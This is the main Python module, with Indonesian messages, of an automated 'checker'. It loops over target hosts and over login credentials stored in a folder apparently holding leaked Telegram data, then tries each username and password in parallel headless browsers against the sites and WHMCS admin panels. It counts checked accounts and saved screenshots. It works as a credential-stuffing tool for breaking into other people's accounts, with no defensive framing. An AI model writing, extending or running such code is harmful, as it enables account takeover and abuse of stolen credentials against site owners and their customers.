"""Orkestrasi utama: continuous mode checker."""

import asyncio
import os
import random
import sys

from colorama import Fore, Style, init
from playwright.async_api import async_playwright

from app.checker import process_target
from app.config import (
    BROWSER_ARGS,
    DATA_TELE_DIR,
    HEADLESS,
    HOST_FILE,
    IDLE_SLEEP_SECONDS,
    MDCP_POLL_INTERVAL,
    SEMAPHORE_LIMIT,
    TIMEOUT_MS,
    load_whmcs_keywords,
    mdcp_configured,
)
from app.loaders import (
    collect_tasks,
    ensure_log_dir,
    load_checked_accounts,
    load_targets,
)
from app.mdcp_runner import cleanup_local_batch, pull_mdcp_batch
from app import state
from app.state import init_whmcs_saved_urls, reset_round_counters
from app.whmcs import check_whmcs_admin

init(autoreset=True)


async def main() -> None:
    print(Fore.CYAN + "[*] Memulai Continuous Mode untuk Checker...")

    init_whmcs_saved_urls()
    whmcs_keywords = load_whmcs_keywords()

    ensure_log_dir()
    checked_accounts = load_checked_accounts()
    sem = asyncio.Semaphore(SEMAPHORE_LIMIT)

    while True:
        mdcp_batch_paths: list[str] = []
        if mdcp_configured():
            mdcp_batch_paths = await asyncio.to_thread(pull_mdcp_batch)
            if not mdcp_batch_paths:
                print(Fore.YELLOW + f"[!] MDCP: antrian kosong — menunggu {MDCP_POLL_INTERVAL}s...")
                await asyncio.sleep(MDCP_POLL_INTERVAL)
                continue

        try:
            if not os.path.exists(HOST_FILE):
                print(Fore.YELLOW + f"[!] {HOST_FILE} belum ada — menunggu...")
                await asyncio.sleep(IDLE_SLEEP_SECONDS)
                continue

            if not os.path.exists(DATA_TELE_DIR):
                os.makedirs(DATA_TELE_DIR, exist_ok=True)

            targets = load_targets()
            if not targets:
                print(Fore.YELLOW + f"[!] {HOST_FILE} kosong/tidak ada target — menunggu...")
                await asyncio.sleep(IDLE_SLEEP_SECONDS)
                continue

            tasks_to_run, whmcs_check_urls = collect_tasks(
                targets, checked_accounts, whmcs_keywords
            )

            if not tasks_to_run and not whmcs_check_urls:
                print(
                    Fore.YELLOW
                    + f"[!] {len(targets)} target dimuat, tapi 0 kredensial baru cocok di {DATA_TELE_DIR} — menunggu data baru..."
                )
                await asyncio.sleep(IDLE_SLEEP_SECONDS)
                continue

            random.shuffle(tasks_to_run)
            reset_round_counters(len(tasks_to_run))

            if tasks_to_run:
                print(Fore.CYAN + Style.BRIGHT + "\n" + "=" * 60)
                print(Fore.CYAN + Style.BRIGHT + f"  DITEMUKAN {state.total_tasks} DATA LOGIN BARU")
                if whmcs_check_urls:
                    print(
                        Fore.MAGENTA
                        + Style.BRIGHT
                        + f"  + {len(whmcs_check_urls)} URL WHMCS ADMIN UNTUK DICEK"
                    )
                print(
                    Fore.CYAN
                    + Style.BRIGHT
                    + f"  Paralel: {SEMAPHORE_LIMIT} task | Timeout: {TIMEOUT_MS // 1000}s"
                )
                print(Fore.CYAN + Style.BRIGHT + "=" * 60 + "\n")
            elif whmcs_check_urls:
                print(
                    Fore.MAGENTA
                    + Style.BRIGHT
                    + f"\n  {len(whmcs_check_urls)} URL WHMCS ADMIN UNTUK DICEK\n"
                )

            async with async_playwright() as p:
                browser = await p.chromium.launch(headless=HEADLESS, args=BROWSER_ARGS)

                tasks = []
                for domain, admin_url, whmcs_user, whmcs_pass in whmcs_check_urls:
                    tasks.append(
                        check_whmcs_admin(
                            browser, domain, admin_url, whmcs_user, whmcs_pass, sem
                        )
                    )
                for domain, url, username, password in tasks_to_run:
                    tasks.append(
                        process_target(
                            browser, domain, url, username, password, sem, checked_accounts
                        )
                    )

                await asyncio.gather(*tasks)
                await browser.close()

                print(Fore.CYAN + Style.BRIGHT + "\n" + "=" * 60)
                print(
                    Fore.GREEN
                    + Style.BRIGHT
                    + f"  SELESAI! {state.total_tasks} akun dicek | {state.screenshot_counter} tersimpan"
                )
                print(Fore.CYAN + Style.BRIGHT + "=" * 60 + "\n")
        finally:
            # Batch MDCP (kalau ada) SELALU dibersihkan di sini - baru setelah
            # semua akun di dalamnya selesai diproses (atau dilewati karena
            # HOST_FILE/target belum siap) - supaya tidak ditarik ulang terus-
            # menerus di putaran berikutnya.
            if mdcp_batch_paths:
                await asyncio.to_thread(cleanup_local_batch, mdcp_batch_paths)

        await asyncio.sleep(IDLE_SLEEP_SECONDS)


def run() -> None:
    if sys.platform == "win32":
        asyncio.set_event_loop_policy(asyncio.WindowsProactorEventLoopPolicy())

    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print(Fore.RED + "\n[!] Script dihentikan secara paksa oleh pengguna.")
